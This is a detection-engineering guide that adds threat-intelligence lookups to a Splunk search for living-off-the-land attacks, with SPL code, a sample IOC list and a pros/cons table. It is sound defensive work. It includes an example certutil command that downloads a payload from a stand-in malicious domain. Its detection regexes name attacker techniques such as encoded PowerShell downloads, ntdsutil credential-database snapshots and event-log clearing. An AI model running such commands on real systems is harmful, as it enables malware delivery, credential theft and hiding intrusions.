# Threat Intelligence Integration for LOTL Detection

## Overview

This document covers integrating Threat Intelligence (TI) lookups into the LOTL detection mega search, including the pros and cons of this approach.

---

## Threat Intel Lookup Structure

### File: `threat_intel.csv`

| Field | Description | Example |
|-------|-------------|---------|
| `ioc_type` | Type of indicator | ip, domain, hash_sha256, hash_md5, url |
| `ioc_value` | The actual indicator | 185.220.101.42, malicious-domain.com |
| `threat_actor` | Attribution (if known) | Volt Typhoon, APT29, Scattered Spider |
| `malware_family` | Associated malware | CobaltStrike, Emotet, QakBot |
| `confidence` | Intel confidence level | high, medium, low |
| `severity` | Threat severity | critical, high, medium, low |
| `first_seen` | First observation date | 2024-06-15 |
| `last_seen` | Most recent observation | 2025-11-20 |
| `description` | Human-readable context | Known Volt Typhoon C2 infrastructure |

### Sample Entries

```csv
ioc_type,ioc_value,threat_actor,malware_family,confidence,severity
ip,185.220.101.42,Volt Typhoon,N/A,high,critical
domain,malicious-domain.com,Generic,Generic,high,critical
hash_sha256,a1b2c3d4...,Volt Typhoon,CustomBackdoor,high,critical
url,http://evil-site.com/payload.hta,Generic,Generic,high,critical
```

---

## Integration Approach

### Method 1: Extract IOCs from CommandLine and Match

Since Sysmon EID 1 doesn't directly contain network IOCs, we need to **extract potential IOCs from the CommandLine** field.

```
CommandLine: certutil.exe -urlcache -f http://malicious-domain.com/payload.exe
                                       ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
                                       Extract this → match against TI lookup
```

### Method 2: Join with Network Events (Sysmon EID 3)

For IP-based matching, you'd typically join with Sysmon EID 3 (Network Connection) events. This POC focuses on Method 1 for simplicity.

---

## Updated Mega Search with TI Integration

Add this section **after Playbook 2 (Context Enrichment)** and **before Playbook 3 (Statistical Analysis)**:

```spl
``` ========================================= ```
``` THREAT INTELLIGENCE ENRICHMENT          ```
``` ========================================= ```

``` Extract potential IOCs from CommandLine ```

``` Extract domains/URLs from command line ```
| rex field=CommandLine "https?://(?<extracted_domain>[^/\s\"']+)"
| rex field=CommandLine "https?://(?<extracted_url>[^\s\"']+)"

``` Extract IP addresses from command line ```
| rex field=CommandLine "(?<extracted_ip>\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})"

``` TI Lookup: Check extracted domain ```
| lookup threat_intel.csv ioc_value as extracted_domain OUTPUT 
    threat_actor as ti_domain_actor,
    malware_family as ti_domain_malware,
    confidence as ti_domain_confidence,
    severity as ti_domain_severity,
    description as ti_domain_desc

``` TI Lookup: Check extracted IP ```
| lookup threat_intel.csv ioc_value as extracted_ip OUTPUT 
    threat_actor as ti_ip_actor,
    malware_family as ti_ip_malware,
    confidence as ti_ip_confidence,
    severity as ti_ip_severity,
    description as ti_ip_desc

``` TI Lookup: Check extracted URL ```
| lookup threat_intel.csv ioc_value as extracted_url OUTPUT 
    threat_actor as ti_url_actor,
    malware_family as ti_url_malware,
    confidence as ti_url_confidence,
    severity as ti_url_severity,
    description as ti_url_desc

``` Consolidate TI matches ```
| eval ti_matched = if(
    isnotnull(ti_domain_actor) OR isnotnull(ti_ip_actor) OR isnotnull(ti_url_actor),
    1, 0)

| eval ti_threat_actor = coalesce(ti_domain_actor, ti_ip_actor, ti_url_actor, "N/A")
| eval ti_malware = coalesce(ti_domain_malware, ti_ip_malware, ti_url_malware, "N/A")
| eval ti_confidence = coalesce(ti_domain_confidence, ti_ip_confidence, ti_url_confidence, "N/A")
| eval ti_severity = coalesce(ti_domain_severity, ti_ip_severity, ti_url_severity, "N/A")
| eval ti_description = coalesce(ti_domain_desc, ti_ip_desc, ti_url_desc, "No TI match")
| eval ti_ioc = coalesce(extracted_url, extracted_domain, extracted_ip, "N/A")

``` Calculate TI risk score ```
| eval ti_risk = case(
    ti_matched=1 AND ti_severity="critical" AND ti_confidence="high", 70,
    ti_matched=1 AND ti_severity="critical" AND ti_confidence="medium", 55,
    ti_matched=1 AND ti_severity="high" AND ti_confidence="high", 50,
    ti_matched=1 AND ti_severity="high" AND ti_confidence="medium", 40,
    ti_matched=1 AND ti_severity="medium", 30,
    ti_matched=1, 20,
    1=1, 0
)

``` Flag for immediate escalation if high-confidence critical TI match ```
| eval ti_escalate = if(ti_matched=1 AND ti_severity="critical" AND ti_confidence="high", 1, 0)
```

### Update Risk Calculation

Modify the risk aggregation section to include TI:

```spl
``` Calculate total risk score ```
| eval total_risk = 
    signature_risk + 
    parent_child_risk + 
    renamed_risk +
    host_context_risk + 
    user_context_risk +
    service_interactive_risk +
    new_account_risk +
    time_context_risk + 
    path_risk +
    cmd_length_risk +
    stats_risk +
    ti_risk                    ``` <-- ADD THIS ```

``` Apply host criticality modifier ```
| eval total_risk = total_risk * host_risk_modifier

``` Force escalation if TI critical match ```
| eval action = case(
    ti_escalate=1, "ESCALATE_IR",           ``` <-- ADD THIS (priority) ```
    total_risk >= 100, "ESCALATE_IR",
    total_risk >= 70, "TIER2_INVESTIGATE",
    total_risk >= 40, "TIER1_INVESTIGATE",
    total_risk >= 20, "TIER1_REVIEW",
    1=1, "AUTO_CLOSE"
)
```

### Update Risk Factors Summary

```spl
| eval risk_factors = if(ti_risk > 0, 
    risk_factors + "TI Match: " + ti_threat_actor + "/" + ti_malware + " (" + tostring(ti_risk) + "), ", 
    risk_factors)
```

### Update Output Fields

```spl
| table _time host User binary_name CommandLine 
        total_risk severity action risk_factors
        signature_matched parent_child_anomaly binary_renamed
        host_criticality user_privilege is_business_hours
        stats_anomaly
        ti_matched ti_threat_actor ti_malware ti_ioc ti_description    ``` <-- ADD THESE ```
        parent_name parent_child_desc
```

---

## Complete TI-Enhanced Mega Search

Here's the full search with TI integration:

```spl
index=lotl_poc sourcetype=csv OR sourcetype=sysmon EventCode=1
| eval binary_name = mvindex(split(Image, "\\"), -1)
| eval parent_name = mvindex(split(ParentImage, "\\"), -1)

``` ========================================= ```
``` PLAYBOOK 1: SIGNATURE + PARENT-CHILD    ```
``` ========================================= ```

| lookup lolbins.csv binary_name OUTPUT is_lolbin, category as lolbin_category, risk_base as lolbin_risk_base
| where is_lolbin="true"

``` Signature matching ```
| eval sig_certutil_download = if(match(CommandLine, "(?i)certutil.*(-urlcache|-verifyctl)"), 1, 0)
| eval sig_ps_encoded = if(match(CommandLine, "(?i)powershell.*(-enc|-encodedcommand)"), 1, 0)
| eval sig_ps_download = if(match(CommandLine, "(?i)powershell.*downloadstring"), 1, 0)
| eval sig_ps_hidden = if(match(CommandLine, "(?i)powershell.*-nop.*-w\s+hidden"), 1, 0)
| eval sig_ntdsutil = if(match(CommandLine, "(?i)ntdsutil.*(ifm|snapshot|activate\s+instance)"), 1, 0)
| eval sig_netsh_portproxy = if(match(CommandLine, "(?i)netsh.*portproxy.*add"), 1, 0)
| eval sig_wevtutil_clear = if(match(CommandLine, "(?i)wevtutil.*cl.*(security|system)"), 1, 0)
| eval sig_mshta_url = if(match(CommandLine, "(?i)mshta.*http"), 1, 0)
| eval sig_regsvr32_scrobj = if(match(CommandLine, "(?i)regsvr32.*(scrobj|/s.*/n.*/u.*/i)"), 1, 0)
| eval sig_wmic_remote = if(match(CommandLine, "(?i)wmic.*/node:"), 1, 0)

| eval signature_matched = if(sig_certutil_download=1 OR sig_ps_encoded=1 OR sig_ps_download=1 OR sig_ps_hidden=1 OR sig_ntdsutil=1 OR sig_netsh_portproxy=1 OR sig_wevtutil_clear=1 OR sig_mshta_url=1 OR sig_regsvr32_scrobj=1 OR sig_wmic_remote=1, 1, 0)

| eval signature_risk = 0
    + if(sig_certutil_download=1, 60, 0)
    + if(sig_ps_encoded=1, 45, 0)
    + if(sig_ps_download=1, 55, 0)
    + if(sig_ps_hidden=1, 50, 0)
    + if(sig_ntdsutil=1, 80, 0)
    + if(sig_netsh_portproxy=1, 55, 0)
    + if(sig_wevtutil_clear=1, 65, 0)
    + if(sig_mshta_url=1, 60, 0)
    + if(sig_regsvr32_scrobj=1, 65, 0)
    + if(sig_wmic_remote=1, 45, 0)

``` Parent-Child Detection ```
| eval parent_name_upper = upper(parent_name)
| eval binary_name_upper = upper(binary_name)
| lookup parent_child_anomalies.csv parent_name as parent_name_upper, child_name as binary_name_upper 
    OUTPUT is_anomaly as parent_child_anomaly, risk_score as parent_child_risk
| eval parent_child_risk = coalesce(parent_child_risk, 0)

``` Binary Renamed Detection ```
| eval binary_renamed = if(binary_name != OriginalFileName AND isnotnull(OriginalFileName) AND OriginalFileName != "", 1, 0)
| eval renamed_risk = if(binary_renamed=1, 50, 0)

``` ========================================= ```
``` PLAYBOOK 2: CONTEXT ENRICHMENT          ```
``` ========================================= ```

``` Host Context ```
| lookup assets.csv hostname as host OUTPUT criticality as host_criticality, role as host_role, risk_modifier as host_risk_modifier
| eval host_criticality = coalesce(host_criticality, "unknown")
| eval host_risk_modifier = coalesce(host_risk_modifier, 1.0)
| eval host_context_risk = case(host_criticality="critical", 30, host_criticality="high", 20, 1=1, 0)

``` User Context ```
| lookup identities.csv username as User OUTPUT privilege as user_privilege, is_service_account, is_new_account
| eval user_privilege = coalesce(user_privilege, "unknown")
| eval user_context_risk = case(user_privilege="domain_admin", 25, user_privilege="local_admin", 15, user_privilege="service_account", 20, 1=1, 0)
| eval service_interactive_risk = if(is_service_account="true" AND match(Image, "(?i)powershell|cmd.exe"), 30, 0)
| eval new_account_risk = if(is_new_account="true", 15, 0)

``` Time Context ```
| eval hour = strftime(_time, "%H")
| eval day_of_week = strftime(_time, "%w")
| eval is_business_hours = if(hour >= 8 AND hour < 18, 1, 0)
| eval is_change_window = if((day_of_week=4 AND hour >= 22) OR (day_of_week=5 AND hour < 6), 1, 0)
| eval time_context_risk = case(is_change_window=1, -10, is_business_hours=0, 15, 1=1, 0)

``` Path Context ```
| eval suspicious_path = if(match(Image, "(?i)\\\\(temp|tmp|appdata|downloads)\\\\"), 1, 0)
| eval path_risk = if(suspicious_path=1, 20, 0)

``` Command Length ```
| eval cmd_length = len(CommandLine)
| eval cmd_length_risk = case(cmd_length > 1000, 25, cmd_length > 500, 15, 1=1, 0)

``` ========================================= ```
``` THREAT INTELLIGENCE ENRICHMENT          ```
``` ========================================= ```

``` Extract IOCs from CommandLine ```
| rex field=CommandLine "https?://(?<extracted_domain>[^/\s\"']+)"
| rex field=CommandLine "https?://(?<extracted_url>[^\s\"']+)"
| rex field=CommandLine "(?<extracted_ip>\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})"

``` TI Lookups ```
| lookup threat_intel.csv ioc_value as extracted_domain OUTPUT 
    threat_actor as ti_domain_actor, malware_family as ti_domain_malware,
    confidence as ti_domain_confidence, severity as ti_domain_severity, description as ti_domain_desc

| lookup threat_intel.csv ioc_value as extracted_ip OUTPUT 
    threat_actor as ti_ip_actor, malware_family as ti_ip_malware,
    confidence as ti_ip_confidence, severity as ti_ip_severity, description as ti_ip_desc

| lookup threat_intel.csv ioc_value as extracted_url OUTPUT 
    threat_actor as ti_url_actor, malware_family as ti_url_malware,
    confidence as ti_url_confidence, severity as ti_url_severity, description as ti_url_desc

``` Consolidate TI ```
| eval ti_matched = if(isnotnull(ti_domain_actor) OR isnotnull(ti_ip_actor) OR isnotnull(ti_url_actor), 1, 0)
| eval ti_threat_actor = coalesce(ti_domain_actor, ti_ip_actor, ti_url_actor, "N/A")
| eval ti_malware = coalesce(ti_domain_malware, ti_ip_malware, ti_url_malware, "N/A")
| eval ti_confidence = coalesce(ti_domain_confidence, ti_ip_confidence, ti_url_confidence, "N/A")
| eval ti_severity = coalesce(ti_domain_severity, ti_ip_severity, ti_url_severity, "N/A")
| eval ti_description = coalesce(ti_domain_desc, ti_ip_desc, ti_url_desc, "")
| eval ti_ioc = coalesce(extracted_url, extracted_domain, extracted_ip, "")

``` TI Risk Score ```
| eval ti_risk = case(
    ti_matched=1 AND ti_severity="critical" AND ti_confidence="high", 70,
    ti_matched=1 AND ti_severity="critical", 55,
    ti_matched=1 AND ti_severity="high", 40,
    ti_matched=1, 25,
    1=1, 0)

| eval ti_escalate = if(ti_matched=1 AND ti_severity="critical" AND ti_confidence="high", 1, 0)

``` ========================================= ```
``` PLAYBOOK 3: STATISTICAL ANALYSIS        ```
``` ========================================= ```

| lookup baseline_stats.csv username as User, binary_name OUTPUT avg_daily_exec, stdev_daily_exec
| eval avg_daily_exec = coalesce(avg_daily_exec, 0)
| eval stdev_daily_exec = coalesce(stdev_daily_exec, 0)
| eval stats_anomaly = case(avg_daily_exec=0 AND stdev_daily_exec=0, "first_time_binary", 1=1, "normal")
| eval stats_risk = if(stats_anomaly="first_time_binary", 25, 0)

``` ========================================= ```
``` RISK AGGREGATION & DECISION             ```
``` ========================================= ```

| eval total_risk = signature_risk + parent_child_risk + renamed_risk + host_context_risk + user_context_risk + service_interactive_risk + new_account_risk + time_context_risk + path_risk + cmd_length_risk + stats_risk + ti_risk

| eval total_risk = round(total_risk * host_risk_modifier, 0)

| eval action = case(
    ti_escalate=1, "ESCALATE_IR",
    total_risk >= 100, "ESCALATE_IR",
    total_risk >= 70, "TIER2_INVESTIGATE",
    total_risk >= 40, "TIER1_INVESTIGATE",
    total_risk >= 20, "TIER1_REVIEW",
    1=1, "AUTO_CLOSE")

| eval severity = case(total_risk >= 100, "critical", total_risk >= 70, "high", total_risk >= 40, "medium", total_risk >= 20, "low", 1=1, "informational")

``` Build risk factors ```
| eval risk_factors = ""
| eval risk_factors = if(signature_risk > 0, risk_factors + "Sig(" + tostring(signature_risk) + ") ", risk_factors)
| eval risk_factors = if(parent_child_risk > 0, risk_factors + "PC(" + tostring(parent_child_risk) + ") ", risk_factors)
| eval risk_factors = if(renamed_risk > 0, risk_factors + "Rename(" + tostring(renamed_risk) + ") ", risk_factors)
| eval risk_factors = if(host_context_risk > 0, risk_factors + "Host(" + tostring(host_context_risk) + ") ", risk_factors)
| eval risk_factors = if(user_context_risk > 0, risk_factors + "User(" + tostring(user_context_risk) + ") ", risk_factors)
| eval risk_factors = if(ti_risk > 0, risk_factors + "TI:" + ti_threat_actor + "(" + tostring(ti_risk) + ") ", risk_factors)
| eval risk_factors = if(time_context_risk != 0, risk_factors + "Time(" + tostring(time_context_risk) + ") ", risk_factors)
| eval risk_factors = if(stats_risk > 0, risk_factors + "Stats(" + tostring(stats_risk) + ") ", risk_factors)

| table _time host User binary_name CommandLine total_risk severity action risk_factors ti_matched ti_threat_actor ti_ioc ti_description signature_matched parent_child_anomaly binary_renamed host_criticality user_privilege

| sort - total_risk
```

---

## Pros and Cons of TI Integration

### PROS

| Advantage | Description |
|-----------|-------------|
| **Instant Attribution** | When TI matches, you immediately know the threat actor/malware family |
| **High Confidence Escalation** | Known-bad IOCs justify immediate escalation without waiting for behavioral analysis |
| **Contextual Enrichment** | Adds "why this matters" to the alert (e.g., "This IP is Volt Typhoon C2") |
| **Reduces Investigation Time** | Analyst doesn't need to manually check IOCs against external sources |
| **Historical Context** | first_seen/last_seen shows if IOC is fresh or stale |
| **Low Compute Cost** | Simple lookup operation, very fast |
| **Easy to Update** | Just update the CSV (or connect to TI platform API) |
| **Compliance Friendly** | Demonstrates use of threat intelligence in detection program |

### CONS

| Disadvantage | Description | Mitigation |
|--------------|-------------|------------|
| **Reactive, Not Proactive** | Only detects KNOWN threats; novel attacks won't match | Combine with behavioral detection (which we do) |
| **IOC Decay** | IOCs become stale; attackers rotate infrastructure | Include last_seen date, auto-expire old IOCs |
| **False Positives from Shared Hosting** | Legitimate services on same IP as malware | Use confidence scoring, require multiple signals |
| **Limited Extraction** | Can only match IOCs that appear in CommandLine | Add network event correlation (Sysmon EID 3) |
| **Maintenance Burden** | TI feeds need constant updates | Automate feed ingestion or use commercial TI |
| **Over-Reliance Risk** | Teams may ignore alerts without TI match | TI is ONE signal, not the only signal |
| **Privacy/Legal** | Some TI sources have usage restrictions | Verify license for each TI feed |
| **Volume vs. Quality** | Large TI feeds have many low-quality IOCs | Filter by confidence, use curated feeds |

---

## Best Practices for TI Integration

### 1. Use Confidence Scoring

Don't treat all TI matches equally:

```spl
| eval ti_risk = case(
    ti_confidence="high" AND ti_severity="critical", 70,    ``` High confidence = high risk ```
    ti_confidence="medium" AND ti_severity="critical", 45,  ``` Medium confidence = moderate risk ```
    ti_confidence="low", 15,                                 ``` Low confidence = low risk ```
    1=1, 0
)
```

### 2. Implement IOC Expiration

Stale IOCs cause false positives:

```spl
| eval ioc_age_days = floor((now() - strptime(last_seen, "%Y-%m-%d")) / 86400)
| eval ti_risk = if(ioc_age_days > 90, ti_risk * 0.5, ti_risk)  ``` Reduce risk for old IOCs ```
```

### 3. Combine with Behavioral Signals

TI match alone shouldn't be the only escalation criteria:

```spl
| eval action = case(
    ti_escalate=1 AND (signature_matched=1 OR parent_child_anomaly="true"), "ESCALATE_IR",  ``` TI + behavior ```
    ti_escalate=1, "TIER2_INVESTIGATE",                                                      ``` TI alone = investigate ```
    ...
)
```

### 4. Track TI Effectiveness

Measure how often TI matches lead to true positives:

```spl
index=risk ti_matched=1
| stats count as ti_alerts, 
        sum(eval(if(was_true_positive="yes", 1, 0))) as ti_true_positives
| eval ti_precision = round(ti_true_positives / ti_alerts * 100, 2)
```

### 5. Layer Multiple TI Sources

Don't rely on a single feed:

| Source | Strength | Weakness |
|--------|----------|----------|
| Commercial TI (Recorded Future, etc.) | High quality, curated | Expensive |
| Open Source (AlienVault OTX, etc.) | Free, community-driven | Variable quality |
| Internal TI (from your own IR) | Highly relevant | Limited scope |
| Industry ISACs | Sector-specific | May have sharing delays |

---

## Expected Results with TI

### Events That Should Now Match TI

| Scenario | IOC | Expected TI Match |
|----------|-----|-------------------|
| TP-1: Certutil download | malicious-domain.com | ✅ TI Match (+70 risk) |
| TP-7: MSHTA URL | evil-site.com | ✅ TI Match (+70 risk) |
| Other attacks | Various | ❌ No TI Match (but caught by behavior) |

### Risk Score Impact

| Scenario | Before TI | After TI | Change |
|----------|-----------|----------|--------|
| TP-1 (certutil + TI match) | ~100 | ~170 | +70 |
| TP-7 (mshta + TI match) | ~80 | ~150 | +70 |
| TP-2 (Office macro, no TI) | ~120 | ~120 | +0 |

---

## Summary

TI integration is a **valuable addition** but should be:

1. **One signal among many** - not the sole decision maker
2. **Confidence-weighted** - high-confidence IOCs matter more
3. **Freshness-aware** - old IOCs are less reliable
4. **Combined with behavior** - TI + suspicious behavior = high confidence
5. **Regularly maintained** - stale feeds cause problems

The updated mega search demonstrates this balanced approach.
